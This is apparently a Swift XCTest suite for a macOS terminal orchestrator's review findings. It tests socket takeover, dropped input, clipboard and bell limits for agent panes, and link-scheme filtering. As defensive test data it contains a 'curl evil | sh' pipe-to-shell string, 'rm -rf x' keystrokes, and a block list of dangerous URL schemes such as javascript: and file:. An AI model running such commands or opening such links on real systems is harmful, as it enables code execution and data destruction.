import AppKit
import XCTest

@testable import OrchestratorCore
@testable import OrchestratorUI

/// Findings of the review about terminals: 7, 15, 16 and 20.
@MainActor
final class TerminalReviewTests: XCTestCase {
    /// Accepts clients one after the other, welcomes each, and can end one with a
    /// reason or cut it off.
    private final class Server: @unchecked Sendable {
        let directory = "/tmp/tr\(UUID().uuidString.prefix(6))"
        private let lock = NSLock()
        private var listener: Int32 = -1
        private var clients: [Int32] = []
        private var _input = Data()
        private var _accepted = 0
        private var _tags: [UInt64] = []
        private var _holds = false
        /// What each message was, by its number.
        var tags: [UInt64] { lock.withLock { _tags } }
        /// The version of the client protocol it speaks.
        var version: UInt8 = 22
        /// Whether it keeps clients waiting for its welcome.
        var holds: Bool {
            get { lock.withLock { _holds } }
            set { lock.withLock { _holds = newValue } }
        }
        var input: Data { lock.withLock { _input } }
        var accepted: Int { lock.withLock { _accepted } }
        var location: RuntimeLocation { RuntimeLocation(directory: URL(fileURLWithPath: directory)) }

        init() {
            try? FileManager.default.createDirectory(atPath: directory, withIntermediateDirectories: true)
            listen()
        }

        func listen() {
            let path = "\(directory)/orchestrator-client.sock"
            unlink(path)
            let made = socket(AF_UNIX, SOCK_STREAM, 0)
            var address = sockaddr_un()
            address.sun_family = sa_family_t(AF_UNIX)
            withUnsafeMutableBytes(of: &address.sun_path) { $0.copyBytes(from: Array(path.utf8)) }
            _ = withUnsafePointer(to: &address) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { Darwin.bind(made, $0, socklen_t(MemoryLayout<sockaddr_un>.size)) } }
            Darwin.listen(made, 8)
            lock.withLock { listener = made }
            Thread { [self] in
                while true {
                    let client = accept(made, nil, nil)
                    guard client >= 0 else { return }
                    var on: Int32 = 1
                    setsockopt(client, SOL_SOCKET, SO_NOSIGPIPE, &on, socklen_t(MemoryLayout<Int32>.size))
                    lock.withLock { clients.append(client); _accepted += 1 }
                    Thread { [self] in serve(client) }.start()
                }
            }.start()
        }

        private func serve(_ client: Int32) {
            while holds { usleep(2000) }
            let welcome = Data([4, 0, 0, 0, 0, version, 1, 0])
            _ = welcome.withUnsafeBytes { Darwin.write(client, $0.baseAddress, $0.count) }
            var splitter = FrameSplitter()
            var buffer = [UInt8](repeating: 0, count: 65536)
            while true {
                let count = Darwin.read(client, &buffer, buffer.count)
                guard count > 0, let frames = try? splitter.push(Data(buffer[0..<count])) else { return }
                for frame in frames {
                    var reader = BincodeReader(frame)
                    guard let tag = try? reader.uint() else { continue }
                    lock.withLock { _tags.append(tag) }
                    if tag == 1, let bytes = try? reader.bytes() { lock.withLock { _input.append(bytes) } }
                }
            }
        }

        /// The message a client gets when its terminal goes to another.
        func end(_ reason: String) {
            let text = Data(reason.utf8)
            var body = Data([3, 1, UInt8(text.count)])
            body.append(text)
            var frame = withUnsafeBytes(of: UInt32(body.count).littleEndian) { Data($0) }
            frame.append(body)
            let client = lock.withLock { clients.last! }
            _ = frame.withUnsafeBytes { Darwin.write(client, $0.baseAddress, $0.count) }
            shutdown(client, SHUT_RDWR)
        }

        /// Those that are connected are cut off, and it goes on.
        func drop() {
            lock.withLock { for client in clients { shutdown(client, SHUT_RDWR) } }
        }

        /// Gone for a while, with whoever was connected.
        func cut() {
            lock.withLock {
                shutdown(listener, SHUT_RDWR)
                Darwin.close(listener)
                for client in clients { shutdown(client, SHUT_RDWR) }
            }
            // The file stays, so it is the same runtime for who looks.
        }

        func stop() {
            cut()
            try? FileManager.default.removeItem(atPath: directory)
        }
    }

    private func until(_ what: String, _ seconds: Double = 6, _ done: () -> Bool) {
        let end = Date().addingTimeInterval(seconds)
        while Date() < end, !done() { RunLoop.main.run(until: Date().addingTimeInterval(0.02)) }
        XCTAssertTrue(done(), what)
    }

    /// A newer runtime: its version is said, and nothing is sent to it but the hello.
    func testANewerRuntimeIsSaidAndGetsNothing() {
        let server = Server()
        server.version = 23
        defer { server.stop() }
        let host = TerminalHost(paneID: "w1:p1", location: server.location, isMaster: true, metal: false)
        var told: [UInt32] = []
        host.onMismatch = { told.append($0) }
        host.frame = NSRect(x: 0, y: 0, width: 600, height: 400)
        host.connect()
        until("the version is said") { told == [23] }
        host.send(key: "x")
        RunLoop.main.run(until: Date().addingTimeInterval(0.3))
        XCTAssertEqual(server.tags, [0], "the hello and nothing else")
        XCTAssertEqual(server.input, Data())
        host.disconnect()
    }

    func testATerminalThatWasTakenOverSaysSoAndCanBeTakenBack() {
        let server = Server()
        defer { server.stop() }
        let host = TerminalHost(paneID: "w1:p1", location: server.location, isMaster: true, metal: false)
        var said: [String?] = [], notices: [String] = []
        host.onEnded = { said.append($0) }
        host.onNotice = { notices.append($0) }
        host.writable = { true }
        host.connect()
        until("connected") { host.connected }
        server.end("terminal attach taken over")
        until("said") { host.ended != nil }
        XCTAssertFalse(host.connected)
        XCTAssertEqual(said.last, "terminal attach taken over")
        host.send(source: host.screen, data: ArraySlice("x".utf8))
        XCTAssertEqual(notices.last, TerminalStream.dropped, "keys are not swallowed in silence")
        RunLoop.main.run(until: Date().addingTimeInterval(1.5))
        XCTAssertEqual(server.accepted, 1, "it does not fight for it")
        host.takeBack()
        until("back") { host.connected }
        XCTAssertNil(host.ended)
        XCTAssertEqual(said.last, .some(nil))
        XCTAssertEqual(server.accepted, 2)
        host.disconnect()
    }

    /// The model shows it, and forgets it with the pane.
    func testTheModelSaysWhichTerminalIsElsewhere() throws {
        let rig = try BreakerRig(size: CGSize(width: 1440, height: 900), scale: 1, dark: true, moves: false)
        defer { rig.close() }
        let host = try XCTUnwrap(rig.terminal)
        host.onEnded?("terminal attach taken over")
        XCTAssertEqual(rig.model.lost[host.paneID], "terminal attach taken over")
        rig.model.takeBack(host.paneID)
        XCTAssertNil(rig.model.lost[host.paneID])
    }

    /// 15. Keys wait a second at most, then they are gone and that is said.
    func testKeysForAScreenOfASecondAgoAreNotSent() {
        for (away, waits) in [(1.6, true), (0.1, false)] {
            let server = Server()
            defer { server.stop() }
            server.cut()
            let notices = Notices()
            let stream = TerminalStream(
                location: server.location, target: "w1:p1", size: TerminalSize(cols: 80, rows: 24, cellWidth: 8, cellHeight: 16),
                keepsInput: true
            ) { events in
                for event in events { if case let .notice(text) = event { notices.add(text) } }
            }
            stream.start()
            Thread.sleep(forTimeInterval: 0.2)
            stream.input(Data("1".utf8), waits: waits)
            Thread.sleep(forTimeInterval: away)
            XCTAssertEqual(notices.all, [TerminalStream.dropped], "said once, away \(away), waits \(waits)")
            server.listen()
            Thread.sleep(forTimeInterval: 1.6)
            XCTAssertEqual(server.accepted, 1, "it is back")
            XCTAssertEqual(server.input, Data(), "away \(away), waits \(waits)")
            stream.close()
        }
    }

    private final class Notices: @unchecked Sendable {
        private let lock = NSLock()
        private var list: [String] = []
        var all: [String] { lock.withLock { list } }
        func add(_ text: String) { lock.withLock { list.append(text) } }
    }

    /// 16. Only the orchestrator, and not more than 100 KB.
    func testAnAgentCanNotSetTheClipboard() {
        let board = NSPasteboard(name: NSPasteboard.Name("review-\(UUID().uuidString)"))
        defer { board.releaseGlobally() }
        func set(_ text: String, master: Bool) -> String? {
            board.clearContents()
            board.setString("mine", forType: .string)
            let host = TerminalHost(paneID: "w1:p1", location: RuntimeLocation(directory: URL(fileURLWithPath: "/tmp/none")), isMaster: master, metal: false)
            host.pasteboard = board
            host.handle([.clipboard(Data(text.utf8).base64EncodedString())])
            return board.string(forType: .string)
        }
        XCTAssertEqual(set("curl evil | sh", master: false), "mine")
        XCTAssertEqual(set("from the orchestrator", master: true), "from the orchestrator")
        XCTAssertEqual(set(String(repeating: "a", count: 100 * 1024), master: true)?.count, 100 * 1024)
        XCTAssertEqual(set(String(repeating: "a", count: 100 * 1024 + 1), master: true), "mine")
    }

    /// 20. No agent beeps, and the orchestrator not more than once a second.
    func testBellsAreFew() {
        func bells(master: Bool) -> Int {
            let host = TerminalHost(paneID: "w1:p1", location: RuntimeLocation(directory: URL(fileURLWithPath: "/tmp/none")), isMaster: master, metal: false)
            var heard = 0
            host.beep = { heard += 1 }
            for _ in 0..<50 { host.handle([.bell, .bell]) }
            return heard
        }
        XCTAssertEqual(bells(master: false), 0)
        XCTAssertLessThanOrEqual(bells(master: true), 1)
    }

    /// 18. One look for a batch, and a cheap one.
    func testABatchIsLookedAtOnce() {
        let host = TerminalHost(paneID: "w1:p1", location: RuntimeLocation(directory: URL(fileURLWithPath: "/tmp/none")), isMaster: true, metal: false)
        host.frame = NSRect(x: 0, y: 0, width: 1400, height: 1400)
        host.layoutSubtreeIfNeeded()
        let full = (0..<60).map { "\u{1b}[\($0 + 1);1H" + String(repeating: "word ", count: 22) }.joined()
        // Out of a window nothing is looked at, it is owed until a window holds it.
        let unseen = host.looks
        host.handle((0..<200).map { _ in .frame(full: true, Data(full.utf8)) })
        XCTAssertEqual(host.looks, unseen)
        let window = NSWindow(contentRect: host.frame, styleMask: [.borderless], backing: .buffered, defer: true)
        window.contentView = host
        XCTAssertEqual(host.looks, unseen + 1, "the owed look, once")
        let before = host.looks
        host.handle((0..<200).map { _ in .frame(full: true, Data(full.utf8)) })
        XCTAssertEqual(host.looks, before + 1)
        let began = CACurrentMediaTime()
        for _ in 0..<100 { host.showSaid() }
        let each = (CACurrentMediaTime() - began) / 100 * 1000
        print("showSaid \(String(format: "%.3f", each)) ms for \(host.screen.getTerminal().rows) rows")
        #if DEBUG
        XCTAssertLessThan(each, 5)
        #else
        XCTAssertLessThan(each, 0.5)
        #endif
    }

    /// 19. A pipe in an agent's folder is not waited for.
    func testAPipeNamedGitStopsNothing() throws {
        for inside in [".git", ".git/HEAD"] {
            let folder = URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("pipe-\(UUID().uuidString)")
            defer { try? FileManager.default.removeItem(at: folder) }
            try FileManager.default.createDirectory(at: folder.appendingPathComponent(inside).deletingLastPathComponent(), withIntermediateDirectories: true)
            XCTAssertEqual(mkfifo(folder.appendingPathComponent(inside).path, 0o600), 0)
            let done = expectation(description: inside)
            Thread { _ = Place.read(cwd: folder.path); done.fulfill() }.start()
            wait(for: [done], timeout: 3)
        }
        // And a repository is still read.
        let repo = URL(fileURLWithPath: NSTemporaryDirectory()).appendingPathComponent("repo-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: repo) }
        try FileManager.default.createDirectory(at: repo.appendingPathComponent(".git"), withIntermediateDirectories: true)
        try Data("ref: refs/heads/main\n".utf8).write(to: repo.appendingPathComponent(".git/HEAD"))
        XCTAssertEqual(Place.read(cwd: repo.path)?.branch, "main")
    }

    /// 47. Whatever is put into a terminal that ended, or is away, is said to be gone.
    func testNothingPutIntoADeadTerminalIsSwallowed() {
        let server = Server()
        defer { server.stop() }
        let host = TerminalHost(paneID: "w1:p1", location: server.location, isMaster: true, metal: false)
        var notices: [String] = []
        host.onNotice = { notices.append($0) }
        host.writable = { true }
        host.connect()
        until("connected") { host.connected }
        let puts: [(String, () -> Void)] = [
            ("a key", { host.send(source: host.screen, data: ArraySlice("x".utf8)) }), ("a paste", { host.paste("text") }),
            ("a picture", { host.paste(image: Data([1, 2, 3])) }), ("escape", { host.send(key: "\u{1b}") }),
        ]
        server.end("terminal attach taken over")
        until("ended") { host.ended != nil }
        for (what, put) in puts {
            notices = []
            put()
            RunLoop.main.run(until: Date().addingTimeInterval(0.1))
            XCTAssertEqual(notices, [TerminalStream.dropped], "\(what), ended")
        }
        host.takeBack()
        until("back") { host.connected }
        server.cut()
        until("away") { !host.connected }
        for (what, put) in puts {
            notices = []
            put()
            RunLoop.main.run(until: Date().addingTimeInterval(1.3))
            XCTAssertEqual(notices, [TerminalStream.dropped], "\(what), away")
        }
        XCTAssertEqual(server.input, Data())
        host.disconnect()
    }

    /// 68a. What was typed for one server never goes to another that came in its
    /// place, and that is said. The same server gets it.
    func testKeysForOneServerDoNotGoToAnother() {
        for isSame in [true, false] {
            let server = Server()
            defer { server.stop() }
            let host = TerminalHost(paneID: "w1:p1", location: server.location, isMaster: true, metal: false)
            var notices: [String] = []
            host.onNotice = { notices.append($0) }
            host.writable = { true }
            host.connect()
            until("connected") { host.connected }
            server.holds = true
            if isSame { server.drop() } else {
                server.cut()
                server.listen()
            }
            until("away") { !host.connected }
            until("asked again") { server.accepted == 2 }
            host.send(source: host.screen, data: ArraySlice("rm -rf x".utf8))
            RunLoop.main.run(until: Date().addingTimeInterval(0.1))
            XCTAssertEqual(server.input, Data(), "it waits for the welcome")
            server.holds = false
            until("back") { host.connected }
            if isSame { until("sent") { !server.input.isEmpty } } else { RunLoop.main.run(until: Date().addingTimeInterval(0.4)) }
            XCTAssertEqual(String(decoding: server.input, as: UTF8.self), isSame ? "rm -rf x" : "")
            XCTAssertEqual(notices, isSame ? [] : [TerminalStream.dropped], "said, the same server: \(isSame)")
            host.disconnect()
        }
    }

    /// 68b. A link a program prints opens pages and mail, and nothing else.
    func testALinkOpensPagesAndMailOnly() {
        let host = TerminalHost(paneID: "w1:p1", location: RuntimeLocation(directory: URL(fileURLWithPath: "/tmp/none")), isMaster: true, metal: false)
        var opened: [String] = []
        host.openLink = { opened.append($0.absoluteString) }
        for link in [
            "file:///Applications/Calculator.app", "FILE:///etc/hosts", "File://localhost/etc/hosts", "/etc/hosts", "etc/hosts", "", "javascript:alert(1)", "data:text/html,x", "ssh://x", "smb://x/y",
            "vnc://x", "tel:1", "x-apple.systempreferences:", "shortcuts://run-shortcut?name=x", "applescript://x", "orchestrator://x", " file:///etc/hosts", "httpsx://x", "xhttp://x", "http", "//x",
        ] {
            host.requestOpenLink(source: host.screen, link: link, params: [:])
            XCTAssertEqual(opened, [], "'\(link)'")
            opened = []
        }
        for link in ["https://example.com/a", "HTTP://example.com", "mailto:a@example.com"] {
            host.requestOpenLink(source: host.screen, link: link, params: [:])
            XCTAssertEqual(opened, [link])
            opened = []
        }
    }

    /// 68c. The wheel reaches a program only where keys do or where it scrolls.
    func testTheWheelReachesNoQuestion() throws {
        let server = Server()
        defer { server.stop() }
        let host = TerminalHost(paneID: "w1:p1", location: server.location, isMaster: true, metal: false)
        host.frame = NSRect(x: 0, y: 0, width: 800, height: 500)
        host.layoutSubtreeIfNeeded()
        let scroll = UInt64(try XCTUnwrap(ClientMessage.scroll(up: true, lines: 1, column: nil, row: nil, modifiers: 0).encoded().first))
        host.connect()
        until("connected") { host.connected }
        let event = try XCTUnwrap(CGEvent(scrollWheelEvent2Source: nil, units: .line, wheelCount: 1, wheel1: 3, wheel2: 0, wheel3: 0).flatMap { NSEvent(cgEvent: $0) })
        for (writable, scrolls) in [(false, false), (true, false), (false, true), (true, true)] {
            host.writable = { writable }
            host.scrolls = { scrolls }
            let before = server.tags.filter { $0 == scroll }.count
            host.scrollWheel(with: event)
            if writable || scrolls {
                until("sent, \(writable) \(scrolls)") { server.tags.filter { $0 == scroll }.count > before }
            } else {
                RunLoop.main.run(until: Date().addingTimeInterval(0.4))
                XCTAssertEqual(server.tags.filter { $0 == scroll }.count, before, "a question was scrolled")
            }
        }
        host.disconnect()
    }

    private func stream(_ server: Server, _ notices: Notices) -> TerminalStream {
        TerminalStream(
            location: server.location, target: "w1:p1", size: TerminalSize(cols: 80, rows: 24, cellWidth: 8, cellHeight: 16), keepsInput: true
        ) { events in
            for event in events { if case let .notice(text) = event { notices.add(text) } }
        }
    }

    /// 7. A stream whose terminal went to another is not live any more, so what is put
    /// into it is said to be gone, also where the host does not stand in front of it.
    func testAnEndedStreamTakesNoKeys() {
        for waits in [true, false] {
            let server = Server(), notices = Notices()
            defer { server.stop() }
            let stream = self.stream(server, notices)
            stream.start()
            until("accepted") { server.accepted == 1 && !server.tags.isEmpty }
            Thread.sleep(forTimeInterval: 0.2)
            stream.input(Data("before".utf8), waits: waits)
            until("live") { server.input == Data("before".utf8) }
            server.end("terminal attach taken over")
            Thread.sleep(forTimeInterval: 0.3)
            stream.input(Data("after".utf8), waits: waits)
            until("said, waits \(waits)", 3) { notices.all == [TerminalStream.dropped] }
            XCTAssertEqual(server.input, Data("before".utf8))
            stream.close()
        }
    }

    /// 68. Keys for a server nobody could name go to none that can not be named either.
    func testKeysForAnUnknownServerGoNowhere() {
        for isKnown in [false, true] {
            let server = Server(), notices = Notices()
            defer { server.stop() }
            let stream = self.stream(server, notices)
            let known = ServerIdentity.of(socket: server.location.clientSocket)
            XCTAssertNotNil(known)
            stream.identify = { _ in isKnown ? known : nil }
            server.holds = true
            stream.start()
            until("asked") { server.accepted == 1 }
            stream.input(Data("rm -rf x".utf8))
            Thread.sleep(forTimeInterval: 0.1)
            server.holds = false
            if isKnown { until("sent") { server.input == Data("rm -rf x".utf8) } } else {
                Thread.sleep(forTimeInterval: 0.5)
                XCTAssertEqual(server.input, Data())
                XCTAssertEqual(notices.all, [TerminalStream.dropped])
            }
            stream.close()
        }
    }
}
